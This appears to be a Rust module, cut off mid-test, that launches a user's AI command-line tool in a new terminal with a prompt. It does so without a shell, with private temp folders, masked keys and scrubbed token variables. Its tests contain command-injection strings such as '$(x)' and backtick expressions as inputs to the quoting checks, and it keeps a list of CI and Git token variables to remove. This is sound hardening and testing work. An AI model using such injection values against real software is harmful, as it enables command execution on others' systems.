//! Hands the failure prompt to the user's AI tool in a new window (Labs).
//!
//! The app writes the command (`argv.json`) and the prompt (`prompt.md`) into
//! a private temp folder and opens a new window that runs Vitaline's own
//! helper mode, `vitaline --ai-handoff <dir>`. The helper starts the tool
//! without a shell, so neither the prompt nor the user's arguments are ever
//! read as shell text. Only the launcher differs between platforms; see
//! `launcher`. Everything else compiles and is tested on every host.

use std::ffi::OsString;
use std::io::Write;
use std::path::{Path, PathBuf};
use std::process::{Command, ExitStatus};
use std::time::{Duration, SystemTime};

use serde::{Deserialize, Serialize};

use crate::aicmd::{self, ValidCommand, PROMPT_PLACEHOLDER};
use crate::model::AiWorkdir;
use crate::prompt::redact::{redact_with, MARKER};

#[cfg(windows)]
mod win;

/// The argument that puts the binary into helper mode.
pub const HELPER_FLAG: &str = "--ai-handoff";

/// Every folder Vitaline creates for a hand-off starts with this.
const DIR_PREFIX: &str = "vitaline-ai-";
const ARGV_FILE: &str = "argv.json";
const PROMPT_FILE: &str = "prompt.md";
/// The empty folder the tool starts in, inside the temp folder, so it does not
/// see the hand-off files.
const WORK_DIR: &str = "work";
/// A hand-off folder older than this was left behind and is swept.
const STALE_AFTER: Duration = Duration::from_secs(24 * 60 * 60);

/// Token variables the tool must not inherit from the terminal's environment.
const SCRUBBED_ENV: &[&str] = &[
    "GITLAB_TOKEN",
    "GITHUB_TOKEN",
    "GH_TOKEN",
    "AZURE_DEVOPS_EXT_PAT",
    "SYSTEM_ACCESSTOKEN",
    "GH_ENTERPRISE_TOKEN",
    "GITHUB_ENTERPRISE_TOKEN",
    "GITLAB_ACCESS_TOKEN",
    "GITLAB_PRIVATE_TOKEN",
    "CI_JOB_TOKEN",
];

#[cfg(not(any(target_os = "macos", windows)))]
const NOT_ON_LINUX: &str = "AI hand-off is not supported on Linux yet; copy the prompt instead.";

/// Opens a new window that runs `<exe> --ai-handoff <dir>`.
pub type Launcher = fn(&Path, &Path) -> Result<(), String>;

/// The one platform switch: this platform's launcher, or why there is none.
pub fn launcher() -> Result<Launcher, &'static str> {
    #[cfg(target_os = "macos")]
    {
        Ok(open_terminal)
    }
    #[cfg(windows)]
    {
        Ok(win::open_terminal)
    }
    #[cfg(not(any(target_os = "macos", windows)))]
    {
        Err(NOT_ON_LINUX)
    }
}

/// Whether the preview offers the hand-off at all.
pub fn offered() -> bool {
    cfg!(any(target_os = "macos", windows))
}

#[cfg(target_os = "macos")]
fn open_terminal(exe: &Path, dir: &Path) -> Result<(), String> {
    use std::os::unix::fs::PermissionsExt;

    let script = dir.join("run.command");
    let text = launch_script(exe, dir)?;
    write_private(&script, text.as_bytes())
        .and_then(|()| std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o700)))
        .map_err(|e| format!("The launch script could not be written: {e}"))?;
    let status = Command::new("/usr/bin/open")
        .args(["-b", "com.apple.Terminal"])
        .arg(&script)
        .status()
        .map_err(|e| format!("Terminal could not be opened: {e}"))?;
    if status.success() {
        Ok(())
    } else {
        Err(format!("Terminal could not be opened: {status}"))
    }
}

/// `text` as one single-quoted `sh` word.
#[cfg_attr(not(target_os = "macos"), allow(dead_code))]
fn shell_quote(text: &str) -> String {
    format!("'{}'", text.replace('\'', r"'\''"))
}

/// The whole of `run.command`: the helper call and nothing else.
#[cfg_attr(not(target_os = "macos"), allow(dead_code))]
fn launch_script(exe: &Path, dir: &Path) -> Result<String, String> {
    let word = |path: &Path| {
        path.to_str()
            .filter(|s| !s.chars().any(char::is_control))
            .map(shell_quote)
            .ok_or_else(|| format!("The path cannot be used in a script: {path:?}"))
    };
    Ok(format!(
        "#!/bin/sh\nexec {} {HELPER_FLAG} {}\n",
        word(exe)?,
        word(dir)?
    ))
}

/// The user's folder for `workdir`, or `None` for a new empty one.
pub fn resolve_workdir(workdir: &AiWorkdir) -> Result<Option<PathBuf>, String> {
    match workdir {
        AiWorkdir::Temp => Ok(None),
        AiWorkdir::Folder { path } => {
            let folder = PathBuf::from(path);
            if !folder.is_absolute() {
                Err(format!(
                    "The AI tool's folder must be a full path: {path:?}. Change it in Settings > Labs."
                ))
            } else if !folder.is_dir() {
                Err(format!(
                    "The AI tool's folder does not exist: {path:?}. Change it in Settings > Labs."
                ))
            } else {
                Ok(Some(folder))
            }
        }
    }
}

/// The command as one line for the preview, `{prompt}` as typed. A part with
/// anything but plain visible ASCII is quoted and escaped, so spaces and hidden
/// or direction-changing characters cannot mislead.
///
/// The notch and the widget show this line too, so keys are masked in it; what
/// is started is `command` as it is. The rule goes argument by argument, and in
/// doubt shows the text whole, since a mask must never hide what will run. Only
/// a plain key (see `is_key`) is masked: after a secret flag, or as the value of
/// `name=` or of a known header. The program is never masked, nor is a word on
/// its own: `uvx <name>` runs what the name says. So keys on their own, inside
/// scripts, JSON or URLs, values with spaces or other special characters, and
/// headers not listed in `header_key` stay visible.
pub fn display_command(command: &ValidCommand) -> String {
    display_command_for(command, cfg!(windows))
}

/// `display_command` with the platform given, so both forms are tested on every
/// host.
fn display_command_for(command: &ValidCommand, windows: bool) -> String {
    let mut line = vec![show_word(&command.program.to_string_lossy(), None, windows)];
    let mut previous = "";
    for word in &command.args {
        line.push(show_word(word, Some(previous), windows));
        previous = word;
    }
    line.join(" ")
}

/// One part of the line. `previous` is `None` for the program. A part holding
/// the marker itself is quoted, so it cannot pass for a mask.
fn show_word(word: &str, previous: Option<&str>, windows: bool) -> String {
    if word.contains(MARKER) {
        return quote_word(word, windows);
    }
    match previous.and_then(|previous| key_in(previous, word)) {
        // A key is always the end of its argument.
        Some(key) => {
            let kept = &word[..word.len() - key.len()];
            display_word_for(&format!("{kept}{MARKER}"), windows)
        }
        None => display_word_for(word, windows),
    }
}

/// The key that the argument `word` holds, after the argument `previous`.
fn key_in<'a>(previous: &str, word: &'a str) -> Option<&'a str> {
    if is_secret_flag(previous) && !is_switch(previous) && is_key(word) {
        return Some(word);
    }
    let assignment = match word.split_once('=') {
        Some(("--env" | "--set-env", value)) => value,
        _ => word,
    };
    assigned_key(assignment).or_else(|| header_key(word))
}

/// Whether `value` can be masked: one run of visible ASCII with nothing a shell
/// or a JSON reader would act on, not a flag, a number (`--max-tokens 4000`) or
/// a switch (`--secret=true`).
fn is_key(value: &str) -> bool {
    !value.is_empty()
        && !value.starts_with('-')
        && value
            .chars()
            .all(|c| c.is_ascii_graphic() && !"\"'\\;|&<>$(){}[]`*?!#%^".contains(c))
        && !value.bytes().all(|c| c.is_ascii_digit())
        && !matches!(value, "true" | "false" | "none" | "null")
}

/// The characters of a flag's or a variable's name.
fn is_name(name: &str) -> bool {
    !name.is_empty()
        && name
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.'))
}

/// A made-up value: the redaction rules are asked whether they would mask it
/// after a name. The rest of their answer is ignored, since they also take a
/// long flag for an encoded key.
const PROBE: &str = "Pr0be9x";

fn masks_probe(text: &str) -> bool {
    !redact_with(text, MARKER).0.contains(PROBE)
}

/// `--api-key`, `--token`, `-password`: the next argument is the key. The last
/// word of the name decides, so `--api-key-helper` is none: its value runs.
/// `--askpass` names a program too, or takes no value.
fn is_secret_flag(word: &str) -> bool {
    word.starts_with('-')
        && is_name(word)
        && !word.to_ascii_lowercase().ends_with("askpass")
        && masks_probe(&format!("{word} {PROBE}"))
}

/// `--ask-pass`, `--skip-auth`: a flag without a value by its first word, so the
/// next argument can be the program that runs. With `=` it does have a value.
fn is_switch(word: &str) -> bool {
    let first = word
        .trim_start_matches('-')
        .split(['-', '_', '.'])
        .next()
        .unwrap_or_default()
        .to_ascii_lowercase();
    matches!(
        first.as_str(),
        "allow"
            | "ask"
            | "disable"
            | "enable"
            | "forward"
            | "hide"
            | "ignore"
            | "inherit"
            | "mask"
            | "no"
            | "preserve"
            | "prompt"
            | "require"
            | "show"
            | "skip"
            | "use"
            | "with"
            | "without"
    )
}

/// Whether the variable, setting or flag `name` holds a key: what
/// `is_secret_flag` says of its last dotted part, and two names it misses.
fn is_secret_name(name: &str) -> bool {
    let last = name.rsplit('.').next().unwrap_or(name);
    matches!(last, "AWS_BEARER_TOKEN_BEDROCK" | "MYSQL_PWD")
        || is_secret_flag(&format!("--{}", last.trim_start_matches('-')))
}

/// `V` of `name=V`, for a secret flag or variable.
fn assigned_key(word: &str) -> Option<&str> {
    let (name, value) = word.split_once('=')?;
    (is_key(value) && is_name(name) && is_secret_name(name)).then_some(value)
}

/// `V` of an argument that is exactly one of these headers, on its own or after
/// `-H` or `--header=`; for `Authorization` also after a scheme word.
fn header_key(word: &str) -> Option<&str> {
    let header = word
        .strip_prefix("--header=")
        .or_else(|| word.strip_prefix("-H"))
        .unwrap_or(word);
    let (name, rest) = header.split_once(':')?;
    let is = |known: &&str| name.eq_ignore_ascii_case(known);
    let authorization = ["authorization", "proxy-authorization"].iter().any(is);
    let known = authorization
        || ["x-api-key", "api-key", "x-goog-api-key", "private-token"]
            .iter()
            .any(is);
    let mut value = rest.trim_start_matches(' ');
    if let Some((scheme, key)) = value.split_once(' ') {
        if authorization && scheme.chars().all(|c| c.is_ascii_alphabetic() || c == '-') {
            value = key.trim_start_matches(' ');
        }
    }
    (known && is_key(value)).then_some(value)
}

fn display_word(word: &str) -> String {
    display_word_for(word, cfg!(windows))
}

/// `display_word` with the platform given, so both forms are tested on every
/// host. Debug formatting doubles every backslash, and a Windows path is full
/// of them, so there a backslash counts as plain and a quoted word escapes
/// everything else Debug would (quotes, control and invisible format
/// characters). Elsewhere the word keeps its Debug form.
fn display_word_for(word: &str, windows: bool) -> String {
    let plain = !word.is_empty()
        && word
            .chars()
            .all(|c| c.is_ascii_graphic() && !matches!(c, '"' | '\'') && (windows || c != '\\'));
    if plain {
        word.to_string()
    } else {
        quote_word(word, windows)
    }
}

fn quote_word(word: &str, windows: bool) -> String {
    if windows {
        let mut quoted = String::from('"');
        for c in word.chars() {
            // As Debug escapes a string -- quotes, control and invisible
            // format characters such as U+202E -- except the backslash.
            match c {
                '\\' | '\'' => quoted.push(c),
                c => quoted.extend(c.escape_debug()),
            }
        }
        quoted.push('"');
        quoted
    } else {
        format!("{word:?}")
    }
}

/// The content of `argv.json`.
#[derive(Debug, PartialEq, Serialize, Deserialize)]
struct HandoffArgv {
    /// The name the UI shows, for the window's title line.
    tool_name: String,
    program: PathBuf,
    /// `{prompt}` is still in place.
    args: Vec<String>,
    /// The folder the tool is started in.
    workdir: PathBuf,
}

/// The OS's per-user temp folder. macOS is asked directly, because the app
/// and the helper in Terminal may not have the same `TMPDIR`.
fn temp_root() -> PathBuf {
    #[cfg(target_os = "macos")]
    if let Some(dir) = darwin_temp_dir() {
        return dir;
    }
    std::env::temp_dir()
}

#[cfg(target_os = "macos")]
fn darwin_temp_dir() -> Option<PathBuf> {
    use std::os::unix::ffi::OsStringExt;

    // `_CS_DARWIN_USER_TEMP_DIR` from <unistd.h>.
    const DARWIN_USER_TEMP_DIR: i32 = 65537;
    extern "C" {
        fn confstr(name: i32, buf: *mut u8, len: usize) -> usize;
    }
    let mut buf = vec![0u8; 1024];
    // SAFETY: `confstr` writes at most `len` bytes into the buffer.
    let needed = unsafe { confstr(DARWIN_USER_TEMP_DIR, buf.as_mut_ptr(), buf.len()) };
    // `needed` counts the terminating NUL.
    if needed < 2 || needed > buf.len() {
        return None;
    }
    buf.truncate(needed - 1);
    Some(PathBuf::from(OsString::from_vec(buf)))
}

/// A new folder `vitaline-ai-<random>` in `root`, for this user only.
fn create_temp_dir(root: &Path) -> std::io::Result<PathBuf> {
    use std::hash::{BuildHasher, Hasher};

    let mut attempts = 0;
    loop {
        // `RandomState` is seeded by the OS; std has no other random source.
        let mut hasher = std::collections::hash_map::RandomState::new().build_hasher();
        hasher.write_u32(std::process::id());
        if let Ok(now) = std::time::UNIX_EPOCH.elapsed() {
            hasher.write_u128(now.as_nanos());
        }
        let dir = root.join(format!("{DIR_PREFIX}{:016x}", hasher.finish()));
        match create_private_dir(&dir) {
            Ok(()) => return Ok(dir),
            Err(e) if e.kind() == std::io::ErrorKind::AlreadyExists && attempts < 10 => {
                attempts += 1;
            }
            Err(e) => return Err(e),
        }
    }
}

fn create_private_dir(dir: &Path) -> std::io::Result<()> {
    #[cfg(unix)]
    {
        use std::os::unix::fs::{DirBuilderExt, PermissionsExt};
        std::fs::DirBuilder::new().mode(0o700).create(dir)?;
        // The umask may have removed owner bits.
        std::fs::set_permissions(dir, std::fs::Permissions::from_mode(0o700))
    }
    #[cfg(windows)]
    {
        // Created with a protected DACL for this user and SYSTEM only.
        win::create_private_dir(dir)
    }
    #[cfg(not(any(unix, windows)))]
    {
        std::fs::create_dir(dir)
    }
}

/// Writes a new file only this user can read; never overwrites one.
fn write_private(path: &Path, content: &[u8]) -> std::io::Result<()> {
    let mut options = std::fs::OpenOptions::new();
    options.write(true).create_new(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        options.mode(0o600);
    }
    options.open(path)?.write_all(content)
}

/// Creates the temp folder with `argv.json` and `prompt.md`. A half-written
/// folder is removed.
fn prepare_folder(
    root: &Path,
    command: &ValidCommand,
    workdir: Option<PathBuf>,
    prompt: &str,
) -> std::io::Result<PathBuf> {
    let dir = create_temp_dir(root)?;
    let written = (|| {
        let workdir = match workdir {
            Some(folder) => folder,
            None => {
                let work = dir.join(WORK_DIR);
                create_private_dir(&work)?;
                work
            }
        };
        let argv = HandoffArgv {
            tool_name: command.tool_name.clone(),
            program: command.program.clone(),
            args: command.args.clone(),
            workdir,
        };
        write_private(&dir.join(ARGV_FILE), &serde_json::to_vec(&argv)?)?;
        write_private(&dir.join(PROMPT_FILE), prompt.as_bytes())
    })();
    match written {
        Ok(()) => Ok(dir),
        Err(e) => {
            let _ = std::fs::remove_dir_all(&dir);
            Err(e)
        }
    }
}

/// Writes the hand-off folder and opens the new window.
pub fn start(
    launch: Launcher,
    command: &ValidCommand,
    workdir: Option<PathBuf>,
    prompt: &str,
) -> Result<(), String> {
    let exe = std::env::current_exe()
        .map_err(|e| format!("Vitaline's own program could not be found: {e}"))?;
    let root = temp_root();
    let dir = prepare_folder(&root, command, workdir, prompt)
        .map_err(|e| format!("The hand-off files could not be written: {e}"))?;
    launch(&exe, &dir).inspect_err(|_| remove_temp_dir(&dir, &root))
}

/// Accepts only a folder Vitaline could have made: `vitaline-ai-*`, directly
/// inside `root`, not a link, and owned by this user with no access for anyone
/// else (Unix: mode 0700; Windows: a protected DACL of this user and SYSTEM).
/// Returns its canonical path. A stray `--ai-handoff /some/path` must not run
/// whatever `argv.json` lies there.
fn check_temp_dir(dir: &Path, root: &Path) -> Result<PathBuf, String> {
    let refuse = |why: &str| Err(format!("Not a Vitaline hand-off folder ({why}): {dir:?}"));
    if !dir.is_absolute() {
        return refuse("not a full path");
    }
    let named = dir
        .file_name()
        .and_then(|n| n.to_str())
        .is_some_and(|n| n.starts_with(DIR_PREFIX));
    if !named {
        return refuse("wrong name");
    }
    let Ok(meta) = std::fs::symlink_metadata(dir) else {
        return refuse("it does not exist");
    };
    if !meta.is_dir() {
        return refuse("not a folder");
    }
    let (Ok(real), Ok(root)) = (dir.canonicalize(), root.canonicalize()) else {
        return refuse("it cannot be resolved");
    };
    if real.parent() != Some(root.as_path()) {
        return refuse("not directly inside the temp folder");
    }
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        if meta.mode() & 0o7777 != 0o700 {
            return refuse("other users may access it");
        }
        if meta.uid() != effective_uid() {
            return refuse("another user owns it");
        }
    }
    #[cfg(windows)]
    win::check_private_dir(&real)?;
    Ok(real)
}

#[cfg(unix)]
fn effective_uid() -> u32 {
    extern "C" {
        fn geteuid() -> u32;
    }
    // SAFETY: `geteuid` takes nothing and cannot fail.
    unsafe { geteuid() }
}

/// Removes `dir` only when it is one of Vitaline's temp folders.
fn remove_temp_dir(dir: &Path, root: &Path) {
    if let Ok(real) = check_temp_dir(dir, root) {
        let _ = std::fs::remove_dir_all(real);
    }
}

/// Removes the hand-off folders in `root` that were left behind: the script
/// never ran, or the helper was killed. Only folders that pass every
/// `check_temp_dir` rule and still hold a prompt or its command: once the tool
/// has started both are gone, and it may still be working in the folder. Links
/// are never followed.
fn sweep(root: &Path, now: SystemTime) {
    let Ok(entries) = std::fs::read_dir(root) else {
        return;
    };
    for entry in entries.flatten() {
        let Ok(dir) = check_temp_dir(&entry.path(), root) else {
            continue;
        };
        let stale = std::fs::symlink_metadata(&dir)
            .and_then(|meta| meta.modified())
            .ok()
            .and_then(|modified| now.duration_since(modified).ok())
            .is_some_and(|age| age > STALE_AFTER);
        let unused = [PROMPT_FILE, ARGV_FILE]
            .iter()
            .any(|name| dir.join(name).exists());
        if stale && unused {
            let _ = std::fs::remove_dir_all(dir);
        }
    }
}

/// `sweep` of the OS temp folder, as of now.
pub fn sweep_stale() {
    sweep(&temp_root(), SystemTime::now());
}

/// Reads the folder and builds the tool's command: the `{prompt}` argument
/// becomes the whole prompt, the token variables are dropped.
fn tool_command(dir: &Path) -> Result<(Command, HandoffArgv), String> {
    let read = |name: &str| {
        std::fs::read_to_string(dir.join(name)).map_err(|e| format!("Could not read {name}: {e}"))
    };
    let argv: HandoffArgv = serde_json::from_str(&read(ARGV_FILE)?)
        .map_err(|e| format!("Could not read {ARGV_FILE}: {e}"))?;
    let prompt = read(PROMPT_FILE)?;
    if !argv.program.is_absolute() || !argv.workdir.is_absolute() {
        return Err(format!("{ARGV_FILE} must hold full paths"));
    }
    if argv
        .args
        .iter()
        .filter(|a| *a == PROMPT_PLACEHOLDER)
        .count()
        != 1
    {
        return Err(format!("{ARGV_FILE} must hold {PROMPT_PLACEHOLDER} once"));
    }
    aicmd::check_flags(&argv.args).map_err(|e| e.to_string())?;
    if let Some(refusal) = aicmd::batch_refusal(&argv.program, cfg!(windows)) {
        return Err(refusal);
    }
    let mut command = Command::new(&argv.program);
    command
        .args(argv.args.iter().map(|arg| {
            if arg == PROMPT_PLACEHOLDER {
                prompt.as_str()
            } else {
                arg.as_str()
            }
        }))
        .current_dir(&argv.workdir);
    for name in SCRUBBED_ENV {
        command.env_remove(name);
    }
    Ok((command, argv))
}

/// Ctrl+C in the window reaches the helper too, and closing the window sends a
/// hang-up. The helper must outlive both to print the exit line and remove the
/// prompt. Called after the tool has started, so the tool does not inherit it.
fn ignore_terminal_signals() {
    #[cfg(unix)]
    {
        // SIGHUP, SIGINT, SIGQUIT and SIG_IGN have these values on macOS and
        // Linux.
        extern "C" {
            fn signal(signum: i32, handler: usize) -> usize;
        }
        for signum in [1, 2, 3] {
            // SAFETY: ignoring a signal installs no handler code.
            unsafe { signal(signum, 1) };
        }
    }
    #[cfg(windows)]
    win::ignore_ctrl_c();
}

/// Deletes the prompt and the command; the folder stays for the tool's `work`.
fn remove_hand_off_files(dir: &Path) {
    for name in [PROMPT_FILE, ARGV_FILE] {
        let _ = std::fs::remove_file(dir.join(name));
    }
}

/// What Windows allows for a command line, in UTF-16 units (`CreateProcessW`,
/// including the terminating NUL).
const COMMAND_LINE_LIMIT: usize = 32_767;

/// An upper bound of the command line Windows builds for the tool, in UTF-16
/// units, with the prompt in place of `{prompt}`: every word quoted, and every
/// `"` and `\` doubled in the way of the worst case of std's quoting, plus a
/// space between words and the NUL.
pub fn command_line_units(command: &ValidCommand, prompt: &str) -> usize {
    let word = |text: &str| {
        2 + text
            .chars()
            .map(|c| c.len_utf16() * if matches!(c, '"' | '\\') { 2 } else { 1 })
            .sum::<usize>()
    };
    let args: usize = command
        .args
        .iter()
        .map(|a| word(if a == PROMPT_PLACEHOLDER { prompt } else { a }) + 1)
        .sum();
    word(&command.program.to_string_lossy()) + args + 1
}

/// Whether "Ask <tool>" can pass `prompt` on: it must be within the byte cap
/// (`bytes_fit`) and, on Windows, the whole escaped command line, which the
/// user's own arguments share, within its limit. `windows` is a parameter so
/// that both answers are tested on every platform.
pub fn ask_fits(windows: bool, bytes_fit: bool, command: &ValidCommand, prompt: &str) -> bool {
    bytes_fit && (!windows || command_line_fits(command, prompt))
}

/// Whether the tool's command line stays within what Windows allows.
pub fn command_line_fits(command: &ValidCommand, prompt: &str) -> bool {
    command_line_units(command, prompt) <= COMMAND_LINE_LIMIT
}

/// The exit code, or `signal <n>`.
fn status_text(status: ExitStatus) -> String {
    #[cfg(unix)]
    {
        use std::os::unix::process::ExitStatusExt;
        if let Some(signal) = status.signal() {
            return format!("signal {signal}");
        }
    }
    match status.code() {
        Some(code) => code.to_string(),
        None => status.to_string(),
    }
}

/// Prints a line; a closed window must not make the helper panic.
fn say(line: &str) {
    let _ = writeln!(std::io::stdout(), "{line}");
}

fn run_tool(dir: &Path) -> Result<String, String> {
    let (mut command, argv) = tool_command(dir)?;
    let title = format!("{} · Vitaline AI hand-off", argv.tool_name.escape_debug());
    #[cfg(windows)]
    win::set_title(&title);
    say(&title);
    say(&format!(
        "Folder: {}",
        display_word(&argv.workdir.to_string_lossy())
    ));
    let mut child = command
        .spawn()
        .map_err(|e| format!("Could not start the tool: {e}"))?;
    ignore_terminal_signals();
    // The tool has the prompt now; nothing needs to stay on disk if the helper
    // or the window is killed.
    remove_hand_off_files(dir);
    child
        .wait()
        .map(status_text)
        .map_err(|e| format!("Could not wait for the tool: {e}"))
}

/// Gives the helper process its console window's handles. Windows only: the
/// release build is a GUI program. Call it before `helper_mode`, and only when
/// the arguments ask for helper mode.
pub fn attach_helper_console(first_arg: Option<&OsString>) {
    #[cfg(windows)]
    if first_arg.is_some_and(|arg| arg == HELPER_FLAG) {
        win::attach_console();
    }
    #[cfg(not(windows))]
    let _ = first_arg;
}

/// Helper mode. Returns the process exit code.
fn run_helper(dir: &Path) -> i32 {
    let root = temp_root();
    let dir = match check_temp_dir(dir, &root) {
        Ok(dir) => dir,
        Err(message) => {
            say(&message);
            return 2;
        }
    };
    let code = match run_tool(&dir) {
        Ok(status) => {
            say(&format!("[ai tool exited: {status}] press Enter to close"));
            0
        }
        Err(message) => {
            say(&format!("{message}\npress Enter to close"));
            1
        }
    };
    let _ = std::io::stdin().read_line(&mut String::new());
    remove_temp_dir(&dir, &root);
    code
}

/// Runs helper mode when `args` (without the program name) ask for it, and
/// returns the exit code. `None` means: start the app.
pub fn helper_mode(mut args: impl Iterator<Item = OsString>) -> Option<i32> {
    if args.next()? != HELPER_FLAG {
        return None;
    }
    Some(match args.next() {
        Some(dir) => run_helper(Path::new(&dir)),
        None => {
            say(&format!("{HELPER_FLAG} needs a folder"));
            2
        }
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn windows_paths_are_shown_without_doubled_backslashes() {
        let path = r"C:\Users\me\.local\bin\claude.exe";
        assert_eq!(display_word_for(path, true), path);
        assert_eq!(
            display_word_for(r"C:\Program Files\Tool\tool.exe", true),
            r#""C:\Program Files\Tool\tool.exe""#
        );
        assert_eq!(display_word_for("a\"b", true), r#""a\"b""#);
        assert_eq!(display_word_for("a\nb", true), r#""a\nb""#);
        // Invisible direction overrides stay visible, as on macOS.
        assert_eq!(display_word_for("x\u{202e}y", true), r#""x\u{202e}y""#);
        // Elsewhere: unchanged Debug form.
        assert_eq!(display_word_for(r"a\b", false), r#""a\\b""#);
        assert_eq!(display_word_for("plain", false), "plain");
    }

    /// A stand-in for the OS temp folder, removed on drop.
    struct Root(PathBuf);

    impl Root {
        fn new() -> Self {
            Root(create_temp_dir(&std::env::temp_dir()).unwrap())
        }
    }

    impl Drop for Root {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    fn command(program: &Path) -> ValidCommand {
        ValidCommand {
            program: program.to_path_buf(),
            args: vec!["-p".into(), "{prompt}".into(), "x {prompt}".into()],
            tool_name: "tool".into(),
        }
    }

    #[test]
    fn paths_are_single_quoted_for_sh() {
        assert_eq!(shell_quote("/a b/c"), "'/a b/c'");
        assert_eq!(shell_quote("/it's"), r"'/it'\''s'");
        assert_eq!(shell_quote("$(x) `y` \"z\""), "'$(x) `y` \"z\"'");
        assert_eq!(
            launch_script(Path::new("/A pp/vit'aline"), Path::new("/tmp/d")).unwrap(),
            "#!/bin/sh\nexec '/A pp/vit'\\''aline' --ai-handoff '/tmp/d'\n"
        );
        assert!(launch_script(Path::new("/a\nb"), Path::new("/d")).is_err());
    }

    #[cfg(unix)]
    #[test]
    fn sh_reads_the_quoted_word_back() {
        let word = "a 'b' $HOME \\ `c` \"d\"";
        let out = Command::new("/bin/sh")
            .arg("-c")
            .arg(format!("printf %s {}", shell_quote(word)))
            .output()
            .unwrap();
        assert_eq!(String::from_utf8(out.stdout).unwrap(), word);
    }

    #[test]
    fn argv_round_trips_and_the_prompt_replaces_its_own_argument() {
        let root = Root::new();
        let program = root.0.join("tool");
        let prompt = "line one\n'two' $(three) {prompt}";
        let dir = prepare_folder(&root.0, &command(&program), None, prompt).unwrap();

        let (built, argv) = tool_command(&dir).unwrap();
        assert_eq!(
            argv,
            HandoffArgv {
                tool_name: "tool".into(),
                program: program.clone(),
                args: command(&program).args,
                workdir: dir.join(WORK_DIR),
            }
        );
        let args: Vec<_> = built.get_args().collect();
        assert_eq!(args, ["-p", prompt, "x {prompt}"]);
        assert_eq!(built.get_program(), program.as_os_str());
        assert_eq!(built.get_current_dir(), Some(dir.join(WORK_DIR).as_path()));
        assert_eq!(std::fs::read_dir(dir.join(WORK_DIR)).unwrap().count(), 0);
    }

    #[test]
    fn a_chosen_folder_is_the_working_folder() {
        let root = Root::new();
        let chosen = root.0.join("project");
        std::fs::create_dir(&chosen).unwrap();
        let dir = prepare_folder(&root.0, &command(&chosen), Some(chosen.clone()), "p").unwrap();
        assert_eq!(tool_command(&dir).unwrap().1.workdir, chosen);
        assert!(!dir.join(WORK_DIR).exists());
        remove_temp_dir(&dir, &root.0);
        assert!(!dir.exists() && chosen.exists());
    }

    #[test]
    fn the_helper_refuses_a_risky_flag() {
        let root = Root::new();
        let mut risky = command(&root.0.join("t"));
        risky.args.push("--yolo".into());
        let dir = prepare_folder(&root.0, &risky, None, "p").unwrap();
        assert_eq!(
            tool_command(&dir).unwrap_err(),
            "--yolo lets the tool act without asking; remove it"
        );
    }

    #[test]
    fn only_old_hand_off_folders_are_swept() {
        let root = Root::new();
        let ours = create_temp_dir(&root.0).unwrap();
        write_private(&ours.join(PROMPT_FILE), b"p").unwrap();
        // The tool has started: its prompt and command are gone.
        let started = create_temp_dir(&root.0).unwrap();
        let other = root.0.join("project");
        create_private_dir(&other).unwrap();
        #[cfg(unix)]
        let link = {
            let link = root.0.join("vitaline-ai-link");
            std::os::unix::fs::symlink(&other, &link).unwrap();
            link
        };

        sweep(&root.0, SystemTime::now());
        assert!(ours.exists(), "a new folder stays");
        sweep(
            &root.0,
            SystemTime::now() + STALE_AFTER + Duration::from_secs(60),
        );
        assert!(!ours.exists());
        assert!(started.exists(), "a tool may still work there");
        assert!(other.exists());
        #[cfg(unix)]
        assert!(std::fs::symlink_metadata(link).is_ok());
    }

    #[cfg(windows)]
    #[test]
    fn windows_has_a_launcher_and_a_prompt_that_fits_its_command_line() {
        assert!(launcher().is_ok() && offered());
        // The prompt is one argument of the tool's command line, which Windows
        // limits to 32 767 UTF-16 units; the rest (program path, other arguments)
        // gets what the cap leaves.
        const _: () = assert!(crate::prompt::CAP_WINDOWS + 8_000 <= 32_767);
    }

    #[test]
    fn the_command_line_bound_counts_escapes_and_the_users_arguments() {
        let tool = |args: &[&str]| ValidCommand {
            program: PathBuf::from("ab"),
            args: args.iter().map(|a| a.to_string()).collect(),
            tool_name: "t".into(),
        };
        // "ab" quoted (4), a space, "xyz" quoted (5), the NUL.
        assert_eq!(
            command_line_units(&tool(&["{prompt}"]), "xyz"),
            4 + 1 + 5 + 1
        );
        // A quote and a backslash count twice; a non-BMP character is two units.
        assert_eq!(
            command_line_units(&tool(&["{prompt}"]), "\"\\\u{1F600}"),
            4 + 1 + 8 + 1
        );
        assert_eq!(
            command_line_units(&tool(&["a b", "{prompt}"]), ""),
            4 + 6 + 3 + 1
        );
        // The user's own arguments take room from the prompt.
        let long = "x".repeat(COMMAND_LINE_LIMIT - 20);
        assert!(command_line_fits(&tool(&["{prompt}"]), &long));
        assert!(!command_line_fits(&tool(&[&long, "{prompt}"]), &long));
        // A prompt of doubled characters at the cap does not fit.
        assert!(!command_line_fits(
            &tool(&["{prompt}"]),
            &"\"".repeat(17_000)
        ));
    }

    #[test]
    fn the_prompt_and_command_are_deleted_once_the_tool_runs() {
        let root = Root::new();
        let dir = prepare_folder(&root.0, &command(&root.0.join("t")), None, "p").unwrap();
        remove_hand_off_files(&dir);
        assert!(!dir.join(PROMPT_FILE).exists() && !dir.join(ARGV_FILE).exists());
        assert!(dir.join(WORK_DIR).is_dir());
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn linux_has_no_hand_off() {
        assert_eq!(launcher().err(), Some(NOT_ON_LINUX));
        assert!(!offered());
    }

    #[test]
    fn the_token_variables_are_dropped() {
        assert_eq!(
            SCRUBBED_ENV,
            [
                "GITLAB_TOKEN",
                "GITHUB_TOKEN",
                "GH_TOKEN",
                "AZURE_DEVOPS_EXT_PAT",
                "SYSTEM_ACCESSTOKEN",
                "GH_ENTERPRISE_TOKEN",
                "GITHUB_ENTERPRISE_TOKEN",
                "GITLAB_ACCESS_TOKEN",
                "GITLAB_PRIVATE_TOKEN",
                "CI_JOB_TOKEN"
            ]
        );
        let root = Root::new();
        let dir = prepare_folder(&root.0, &command(&root.0.join("t")), None, "p").unwrap();
        let (built, _) = tool_command(&dir).unwrap();
        let removed: Vec<_> = built
            .get_envs()
            .filter(|(_, value)| value.is_none())
            .map(|(name, _)| name.to_string_lossy().into_owned())
            .collect();
        for name in SCRUBBED_ENV {
            assert!(removed.iter().any(|r| r == name), "{name}");
        }
    }

    #[cfg(unix)]
    #[test]
